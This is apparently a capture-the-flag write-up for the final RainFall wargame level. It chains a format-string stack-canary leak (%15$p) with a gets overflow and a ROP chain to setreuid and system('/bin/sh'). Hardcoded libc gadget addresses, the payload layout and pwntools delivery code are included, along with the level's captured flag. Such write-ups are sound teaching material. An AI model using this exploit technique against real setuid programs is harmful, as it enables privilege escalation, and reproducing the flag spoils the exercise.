# RainFall bonus05 — `environ` (format-string canary leak + gets ROP) · final level

- **Goal**: Exploit the SUID binary `/home/bonus05/environ` (SUID flagbonus05, uid 1032) to get a shell and read `/home/flagbonus05/.pass`.
- **Flag**: `nvazef2rudbey6zmn8pe6kqzpjufcigw`
- **Vulnerability**: format string in `trace_query` (canary leak) + `gets` overflow in `handle_input` — **different functions**.
- **Technique**: re-insert the canary leaked in (A) into the (B) overflow → ROP (`setreuid`+`system`).
- **Significance**: the final binary of the whole RainFall journey.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | **Present** | must leak before the overflow |
| NX | Enabled | ROP |
| PIE | Enabled | fixed since ASLR off (`0x555555554000`) |
| Full RELRO | Enabled | GOT not writable → stack ROP |
| ASLR | Disabled (`=0`) | libc fixed → leak **only the canary** |

> Every mitigation is on, but with ASLR off the real barrier is **just the stack canary**.

---

## 2. Structure & Vulnerability (two bugs in different functions)

```c
// main: init_vault(); print_banner(); trace_query(); handle_input();

// (A) trace_query — format string (runs first)
fgets(buf, 0x40, stdin);  printf("Resolving "); printf(buf);   // <-- format!

// (B) handle_input — gets overflow
info_leak();              // prints environ@, vault@ (unused since ASLR off)
gets(rbp-0x60);           // <-- unbounded, canary present
```

**The link**: the canary is process-global (TLS) → re-inserting the value leaked in (A) into (B) passes `__stack_chk_fail`.

---

## 3. Exploit — leak (A) → overflow (B)

**Canary position `%15$p`**: in `trace_query`, `sub rsp,0x50`, canary `rbp-0x8=rsp+0x48`, `%N$p=[rsp+(N-6)*8]` → `(N-6)*8=0x48` → **N=15**.
```
1) trace_query fgets  ->  "%13$p.%14$p.%15$p.%16$p.%17$p"  (29B, within fgets 0x40 limit)
     printf -> leak canary (%15$p, low byte 00)   # environ@(0x7f..)·vault@(0x55..) filtered by prefix
2) handle_input gets  ->  overflow payload
```

**Overflow payload** (buf `rbp-0x60`, canary `rbp-0x8` → **0x58 = 88**):
```
[0x00] "A"*0x58       # buf ~ just before canary
[0x58] p64(canary)    # re-insert leaked canary
[0x60] "B"*8          # saved rbp
[0x68] ROP            # from the return address
```

### Stack diagram — frame of `handle_input` at `gets(rbp-0x60)`

```
 high addr ┌────────────────────────┐
 off 0x68  │ ROP chain               │ ◄── setreuid(1032,1032); system("/bin/sh")
           ├────────────────────────┤ ◄── return address
 off 0x60  │ saved RBP      (8)       │ ◄── b"B"*8
 off 0x58  │ stack canary   (8)       │ ◄── p64(canary)  ← leaked in trace_query via printf %15$p
           ├────────────────────────┤        (a *different* function, run earlier in main)
 off 0x00  │ buf (to canary = 88)    │ ◄── b"A"*0x58   gets() ▲  (first 4B non-command → returns)
 low addr  └────────────────────────┘

payload = b"A"*0x58 + p64(canary) + b"B"*8 + rop
```

The canary is process-global (TLS), which is what lets a leak in `trace_query` be
restored in `handle_input` even though the two bugs live in different functions.
First 4B non-command (`"AAAA"`) → `puts` → `handle_input` returns → ROP.

**ROP** (`main` has no `setreuid`):
```
setreuid(1032,1032)  ;  pop rdi; &"/bin/sh"  ;  system      (0 alignment rets here)
```
Addresses **hardcoded** (ASLR off): `pop rdi`=`0x7ffff7d0f84b`, `pop rsi`=`0x7ffff7d10b3d`, `setreuid`=`0x7ffff7d27330`, `system`=`0x7ffff7c58750`, `/bin/sh`=`0x7ffff7dcc42f`. Delivery: pwntools + SSH, `recvuntil` on `Trace tag:`/`Resolving`/`Query:`. Alignment is hardcoded 0. If the random canary has a `0x0a`, that run fails → `run_all.sh` retries.

---

## 4. Attack chain & result

```
trace_query  : fgets "%15$p" -> printf leak -> canary
handle_input : gets "A"*88 + canary + "B"*8 + ROP  (first 4B non-command -> puts -> return)
return -> setreuid(1032,1032); system("/bin/sh")
  -> cat /home/flagbonus05/.pass
```
```
canary = 0x83ada2aef5540700
uid=1032(flagbonus05) gid=1017(bonus05) ...
nvazef2rudbey6zmn8pe6kqzpjufcigw
```

---

## 5. Likely Q&A

- **How are the two bugs linked?** → The canary is process-global → leak in `trace_query`, re-insert in `handle_input`.
- **What to leak?** → Just the canary (ASLR off → `info_leak`'s environ·vault are unneeded).
- **Format-length caution?** → Keep 5 `%p` (29B) within the `fgets(0x40)` limit — overshoot leaves leftovers that contaminate the next input (level10 lesson).
- **Everything mitigated?** → Even with Full RELRO + canary + PIE, one disabled ASLR lets "canary leak + gets ROP" through.

## 6. Stack 16-byte alignment — the one-bit `ret` knob

**Symptom.** With an extra alignment gadget in the chain:
```python
rop += p64(RET_GADGET)   # this line present
```
login OK, canary leak OK, `setreuid` runs — but **the shell never spawns and the process hits EOF with no crash message**. Commenting this line out (0 alignment `ret`s) spawns the shell.

**Cause — 16-byte alignment.** `system()` internally uses SSE instructions such as `movaps`, which **require their operand to be 16-byte aligned**. The x86-64 ABI guarantees "on entry via `call`, the stack is aligned", but **ROP enters via `ret`**, so the alignment responsibility is pushed onto the payload.

**What one `ret` does.** There are only two alignment states (aligned ≡0 / misaligned ≡8, mod 16). Every ROP slot is 8 bytes, so a single `ret` moves RSP by 8 = **flips the alignment parity once**. `environ` is **already aligned**; an `ret` borrowed from the level07 recipe would **break** alignment → instant death inside `system`'s `movaps`.

(Per binary: level06 = 0, level07 = 1, bonus03/04/05 = 0 is correct. The parity is fixed by the vulnerable frame size and the number of push/ret hops taken to reach `system`.)

**Termination is a CPU exception, not a watchdog.** No monitor or security guard detects and kills it — the **CPU itself** raises a **#GP (General Protection) exception** because an unaligned `movaps` is illegal, and the **kernel converts it to SIGSEGV**. This differs from an ordinary segfault (bad **address** → #PF): here the address is valid, the instruction is simply **illegal at that alignment**.

| Case | Cause | CPU exception |
| --- | --- | --- |
| Ordinary segfault | bad address access | #PF |
| This alignment crash | address valid, alignment rule violated | #GP |

> **Bottom line**: `system` requires 16-byte alignment → one `ret` shifts RSP by 8 and toggles alignment. `environ` starts aligned, so adding that `ret` misaligns it and `system`'s `movaps` makes the CPU throw #GP (kernel → SIGSEGV). Alignment is a per-binary **1-bit knob** — hardcoded to **0 `ret`s** here; add one only if `system` segfaults.

---

## 7. Cleanup stabilization — `recvall` → `recvrepeat`

Like bonus03, `environ` leaks a random canary on every run. On the ~1/8 runs where that canary contains a `0x0a` byte, `gets()` truncates the payload, **no shell spawns, and `environ` keeps looping on its prompt**. `recvall` receives *until EOF*; with the prompt stream still arriving its timeout keeps resetting and it **never returns** → the run would hang for minutes. The ending uses a bounded read + explicit close instead:
```python
sleep(0.5)                            # let system()'s shell spawn
io.sendline(b'cat /home/flagbonus05/.pass')
print(io.recvrepeat(2).decode(errors='replace'))   # hard 2s cap, no EOF-wait
io.close()                            # close explicitly so cleanup can't hang
```
`recvrepeat(2)` returns after a **hard 2-second cap** regardless of incoming data, and `io.close()` returns immediately even while the process is still alive, so a flaky run **fails fast instead of hanging** (the flaky run itself is retried by `run_all.sh`).

---

## References
- nm: https://man7.org/linux/man-pages/man1/nm.1.html
- format string / ret2libc: https://ir0nstone.gitbook.io/notes/binexp
- stack leak via `__environ`: https://ir0nstone.gitbook.io/notes/binexp/stack/aslr/bypassing-aslr-with-an-information-leak

> **Fact-check**: canary (`%15$p`), padding (88), libc offsets, flagbonus05 uid (1032) — measured on this machine (ASLR off, glibc 2.39).
